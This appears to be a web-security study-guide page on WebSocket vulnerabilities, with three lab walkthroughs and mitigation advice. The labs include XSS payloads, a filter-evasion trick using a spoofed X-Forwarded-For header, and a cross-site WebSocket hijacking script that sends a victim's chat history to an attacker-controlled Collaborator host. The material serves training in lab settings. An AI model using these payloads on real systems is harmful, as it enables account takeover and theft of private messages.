[Home](../README.md) / [Web security](README.md) / Browser attacks

# WebSocket vulnerabilities

| Reference | Details |
|---|---|
| **Summary** | Input validation or handshake weaknesses in WebSocket communication. |
| **Impact** | Disclosure of messages and delivery of malicious content to other users. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-1385](https://cwe.mitre.org/data/definitions/1385.html), [CWE-79](https://cwe.mitre.org/data/definitions/79.html) |
| **OWASP Top 10 (2025)** | A01 Broken Access Control |
| **Where to test** | Chat and live data features, the WebSocket handshake, message content |
| **Tools** | Burp Suite (WebSockets history) |
| **Remediation** | Protect the handshake against CSRF and validate every message on the server. |
| **Practice** | 3 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Labs](#labs) · [Mitigation](#mitigation)

## Description

A WebSocket keeps a connection open so the browser and server can send messages at any time. It is used for chat and streaming. Burp shows the messages under **Proxy > WebSockets history**.

## Impact

- Common web vulnerabilities, such as XSS and SQL injection, through message content.
- Disclosure of private messages through a connection opened by another site.
- Actions performed as the victim.

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Change a message</b></summary>

**Goal:** Show an alert in the support agent's browser.

**Method:** Input is encoded by the browser only. Changing the message in transit bypasses this control.

**Steps**

1. Send a chat message and find it in **WebSockets history**.
2. Send another with `<`. The browser encodes it.
3. Turn on intercept, send a message and replace the text with:

```html
<img src=1 onerror='alert(1)'>
```

</details>

<details>
<summary><b>Lab 2: Change the handshake</b></summary>

**Goal:** Show an alert although the site blocks you.

**Method:** The block is based on the IP address, which a header can override. The payload is then obfuscated.

**Steps**

1. Send the first lab's payload from Repeater. It is blocked, and so is your address.
2. Click **Reconnect** and add this header to the handshake:

```http
X-Forwarded-For: 1.1.1.1
```

3. Use mixed letters and backticks to pass the filter:

```html
<img src=1 oNeRrOr=alert`1`>
```

</details>

<details>
<summary><b>Lab 3: Cross-site WebSocket hijacking</b></summary>

**Goal:** Read the victim's chat and log in as them.

**Method:** The handshake relies only on cookies, so another site can open the connection as the victim.

**Steps**

1. Open the chat and reload the page. `READY` makes the server send all earlier messages.
2. Check the handshake. It has no CSRF token.
3. Put this on the exploit server and deliver it:

```html
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() {
  ws.send("READY");
};
ws.onmessage = function(event) {
  fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: event.data});
};
</script>
```

4. Poll **Collaborator**, find the password in the chat and log in.

</details>

## Mitigation

- Use `wss://` (encrypted), not `ws://`.
- Protect the handshake against CSRF.
- Validate data on both the server and the client.

---

Previous: [Prototype pollution](26-prototype-pollution.md) | Next: [Directory traversal](28-directory-traversal.md)
